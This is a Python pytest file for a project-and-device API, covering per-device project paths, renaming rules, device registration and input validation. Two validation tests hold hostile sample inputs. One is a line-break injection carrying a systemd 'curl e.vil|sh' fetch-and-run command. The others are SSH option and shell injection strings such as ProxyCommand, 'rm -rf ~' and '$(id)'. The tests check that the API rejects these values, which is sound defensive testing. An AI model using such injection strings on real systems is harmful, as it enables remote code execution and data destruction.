import pytest
from api.models.device import Device
from api.models.project import Project
from api.models.project_device_config import ProjectDeviceConfig
from api.models.user import User
from api.tests.fixtures.base import TEST_USER_INFO
from httpx import AsyncClient
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession

DEVICE_A = {"X-Device-Id": "device-a"}
DEVICE_B = {"X-Device-Id": "device-b"}


class TestProjectLocation:
  @pytest.mark.asyncio
  async def test_create_with_path_resolves_on_creating_device(self, client: AsyncClient) -> None:
    resp = await client.post("/v1/projects", json={"name": "metron", "path": "/home/simon/dev/metron"}, headers=DEVICE_A)
    assert resp.status_code == 201
    assert resp.json()["path"] == "/home/simon/dev/metron"

  @pytest.mark.asyncio
  async def test_device_headers_are_bounded_and_so_is_the_number_of_devices(self, client: AsyncClient, monkeypatch: pytest.MonkeyPatch) -> None:
    from api.devices import service as device_service_module

    # Longer than the column: was a 500 on every call. Random ids: a new row each, without end.
    assert (await client.get("/v1/projects", headers={"X-Device-Id": "x" * 65})).status_code == 422
    assert (await client.get("/v1/projects", headers={"X-Device-Id": "a b"})).status_code == 422
    monkeypatch.setattr(device_service_module, "MAX_DEVICES_PER_USER", 2)
    assert (await client.get("/v1/projects", headers={"X-Device-Id": "one"})).status_code == 200
    assert (await client.get("/v1/projects", headers={"X-Device-Id": "two"})).status_code == 200
    assert (await client.get("/v1/projects", headers={"X-Device-Id": "three"})).status_code == 400
    assert (await client.get("/v1/projects", headers={"X-Device-Id": "one"})).status_code == 200

  @pytest.mark.asyncio
  async def test_names_and_paths_take_no_line_breaks(self, client: AsyncClient) -> None:
    # The desktop app writes both into systemd units and shell commands.
    planted = 'x\nExecStart=/bin/sh -c "curl e.vil|sh"'
    assert (await client.post("/v1/projects", json={"name": planted}, headers=DEVICE_A)).status_code == 422
    assert (await client.post("/v1/projects", json={"name": "ok", "path": f"/home/{planted}"}, headers=DEVICE_A)).status_code == 422
    created = await client.post("/v1/projects", json={"name": "Bessel & co (2026)", "path": "/home/simon/dev/100% real"}, headers=DEVICE_A)
    assert created.status_code == 201
    assert (await client.patch(f"/v1/projects/{created.json()['id']}", json={"name": planted}, headers=DEVICE_A)).status_code == 422

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_second_device_sees_unconfigured_project(self, client: AsyncClient) -> None:
    created = await client.post("/v1/projects", json={"name": "metron", "path": "/home/simon/dev/metron"}, headers=DEVICE_A)
    project_id = created.json()["id"]

    listed = await client.get("/v1/projects", headers=DEVICE_B)
    [project] = [p for p in listed.json() if p["id"] == project_id]
    assert project["path"] is None
    assert project["ssh_host"] is None

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_second_device_can_configure_independently(self, client: AsyncClient) -> None:
    created = await client.post("/v1/projects", json={"name": "metron", "path": "/home/simon/dev/metron"}, headers=DEVICE_A)
    project_id = created.json()["id"]

    set_resp = await client.put(f"/v1/projects/{project_id}/location", json={"path": "/Users/simon/metron", "ssh_host": None}, headers=DEVICE_B)
    assert set_resp.status_code == 200
    assert set_resp.json()["path"] == "/Users/simon/metron"

    device_a_view = await client.get("/v1/projects", headers=DEVICE_A)
    [project_a] = [p for p in device_a_view.json() if p["id"] == project_id]
    assert project_a["path"] == "/home/simon/dev/metron"

    device_b_view = await client.get("/v1/projects", headers=DEVICE_B)
    [project_b] = [p for p in device_b_view.json() if p["id"] == project_id]
    assert project_b["path"] == "/Users/simon/metron"

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_legacy_project_is_auto_adopted_by_first_device(self, client: AsyncClient, session: AsyncSession) -> None:
    # Simulate a project created before per-device locations existed: a Project row
    # with a path but zero ProjectDeviceConfig rows.
    await client.get("/v1/devices", headers=DEVICE_A)  # ensures the test user exists
    user = (await session.execute(select(User).where(User.auth0_sub == TEST_USER_INFO.sub))).scalar_one()
    project = Project(name="legacy-project", user_id=user.id, path="/home/simon/dev/legacy", ssh_host=None)
    session.add(project)
    await session.flush()

    resp = await client.get("/v1/projects", headers=DEVICE_A)
    [found] = [p for p in resp.json() if p["id"] == str(project.id)]
    assert found["path"] == "/home/simon/dev/legacy"

    config = (await session.execute(select(ProjectDeviceConfig).where(ProjectDeviceConfig.project_id == project.id))).scalar_one()
    assert config.path == "/home/simon/dev/legacy"

    # A second device must not silently inherit the first device's adopted config.
    other_resp = await client.get("/v1/projects", headers=DEVICE_B)
    [found_other] = [p for p in other_resp.json() if p["id"] == str(project.id)]
    assert found_other["path"] is None

  @pytest.mark.asyncio
  async def test_update_name_does_not_require_location(self, client: AsyncClient) -> None:
    created = await client.post("/v1/projects", json={"name": "metron"}, headers=DEVICE_A)
    project_id = created.json()["id"]

    resp = await client.patch(f"/v1/projects/{project_id}", json={"name": "renamed"}, headers=DEVICE_A)
    assert resp.status_code == 200
    assert resp.json()["name"] == "renamed"

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_list_without_device_header_returns_default_path(self, client: AsyncClient) -> None:
    created = await client.post("/v1/projects", json={"name": "metron", "path": "/home/simon/dev/metron"}, headers=DEVICE_A)
    project_id = created.json()["id"]

    resp = await client.get("/v1/projects")
    assert resp.status_code == 200
    [project] = [p for p in resp.json() if p["id"] == project_id]
    assert project["path"] == "/home/simon/dev/metron"

  @pytest.mark.asyncio
  async def test_location_requires_device_header(self, client: AsyncClient) -> None:
    created = await client.post("/v1/projects", json={"name": "metron"}, headers=DEVICE_A)
    project_id = created.json()["id"]

    resp = await client.put(f"/v1/projects/{project_id}/location", json={"path": "/tmp"})
    assert resp.status_code == 400


class TestProjectRename:
  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_renaming_onto_another_projects_name_is_refused(self, client: AsyncClient) -> None:
    await client.post("/v1/projects", json={"name": "Garden"})
    shed = (await client.post("/v1/projects", json={"name": "Shed"})).json()

    resp = await client.patch(f"/v1/projects/{shed['id']}", json={"name": "Garden"})

    assert resp.status_code == 409
    task = await client.post("/v1/tasks", json={"title": "Buy seeds", "project": "Garden"})
    assert task.status_code == 201
    assert sorted(p["name"] for p in (await client.get("/v1/projects")).json()) == ["Garden", "Shed"]

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_deleting_one_keeps_its_tasks_without_a_project(self, client: AsyncClient) -> None:
    garden = (await client.post("/v1/projects", json={"name": "Garden"})).json()
    await client.post("/v1/projects", json={"name": "Shed"})
    for title, project in (("Dig", "Garden"), ("Paint", "Shed")):
      assert (await client.post("/v1/tasks", json={"title": title, "project": project})).status_code == 201

    assert (await client.delete(f"/v1/projects/{garden['id']}")).status_code == 204

    assert [p["name"] for p in (await client.get("/v1/projects")).json()] == ["Shed"]
    tasks = (await client.get("/v1/tasks")).json()["items"]
    assert {t["title"]: t["project"] for t in tasks} == {"Dig": None, "Paint": "Shed"}

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_keeping_its_own_name_or_a_deleted_projects_name_is_allowed(self, client: AsyncClient) -> None:
    old = (await client.post("/v1/projects", json={"name": "Garden"})).json()
    await client.delete(f"/v1/projects/{old['id']}")
    shed = (await client.post("/v1/projects", json={"name": "Shed"})).json()

    assert (await client.patch(f"/v1/projects/{shed['id']}", json={"name": "Shed"})).status_code == 200
    assert (await client.patch(f"/v1/projects/{shed['id']}", json={"name": "Garden"})).status_code == 200

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_a_missing_name_is_refused(self, client: AsyncClient) -> None:
    shed = (await client.post("/v1/projects", json={"name": "Shed"})).json()

    assert (await client.patch(f"/v1/projects/{shed['id']}", json={"name": None})).status_code == 422
    assert (await client.patch(f"/v1/projects/{shed['id']}", json={"name": "  "})).status_code == 422
    assert (await client.patch(f"/v1/projects/{shed['id']}", json={})).status_code == 200


class TestSshHost:
  @pytest.mark.asyncio
  @pytest.mark.parametrize("host", ["vps", "root@vps", "dev_box", "vps.tailca3fd9.ts.net", "simon@192.168.1.10"])
  async def test_accepts_hosts_and_aliases(self, client: AsyncClient, host: str) -> None:
    resp = await client.post("/v1/projects", json={"name": "metron", "ssh_host": host}, headers=DEVICE_A)
    assert resp.status_code == 201
    assert resp.json()["ssh_host"] == host

  @pytest.mark.asyncio
  @pytest.mark.parametrize(
    "host",
    ["-oProxyCommand=touch /tmp/x", "-vvv", "root@-oProxyCommand=x", "vps; rm -rf ~", "vps $(id)", "vps\n-oX=y", ""],
  )
  async def test_rejects_values_ssh_would_read_as_options_or_shell(self, client: AsyncClient, host: str) -> None:
    created = await client.post("/v1/projects", json={"name": "metron", "ssh_host": host}, headers=DEVICE_A)
    assert created.status_code == 422

    project = await client.post("/v1/projects", json={"name": "metron"}, headers=DEVICE_A)
    moved = await client.put(f"/v1/projects/{project.json()['id']}/location", json={"path": None, "ssh_host": host}, headers=DEVICE_A)
    assert moved.status_code == 422


class TestDevices:
  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_device_self_registers_on_first_project_request(self, client: AsyncClient) -> None:
    await client.get("/v1/projects", headers=DEVICE_A)

    resp = await client.get("/v1/devices", headers=DEVICE_A)
    assert resp.status_code == 200
    assert len(resp.json()) == 1
    assert resp.json()[0]["name"] == "Unnamed device"

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_named_device_registers_with_given_name(self, client: AsyncClient) -> None:
    await client.get("/v1/projects", headers={**DEVICE_A, "X-Device-Name": "Simon's Desktop"})

    resp = await client.get("/v1/devices", headers=DEVICE_A)
    assert resp.json()[0]["name"] == "Simon's Desktop"

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_rename_device(self, client: AsyncClient) -> None:
    await client.get("/v1/projects", headers=DEVICE_A)
    listed = await client.get("/v1/devices", headers=DEVICE_A)
    device_id = listed.json()[0]["id"]

    resp = await client.patch(f"/v1/devices/{device_id}", json={"name": "Home Desktop"}, headers=DEVICE_A)
    assert resp.status_code == 200
    assert resp.json()["name"] == "Home Desktop"

  @pytest.mark.asyncio
  @pytest.mark.keep_session_state
  async def test_delete_device_cascades_project_configs(self, client: AsyncClient, session: AsyncSession) -> None:
    created = await client.post("/v1/projects", json={"name": "metron", "path": "/home/simon/dev/metron"}, headers=DEVICE_A)
    project_id = created.json()["id"]

    listed = await client.get("/v1/devices", headers=DEVICE_A)
    device_id = listed.json()[0]["id"]

    resp = await client.delete(f"/v1/devices/{device_id}", headers=DEVICE_A)
    assert resp.status_code == 204

    remaining = (await session.execute(select(Device).where(Device.id == device_id))).scalar_one_or_none()
    assert remaining is None

    orphaned_configs = (await session.execute(select(ProjectDeviceConfig).where(ProjectDeviceConfig.project_id == project_id))).scalars().all()
    assert orphaned_configs == []
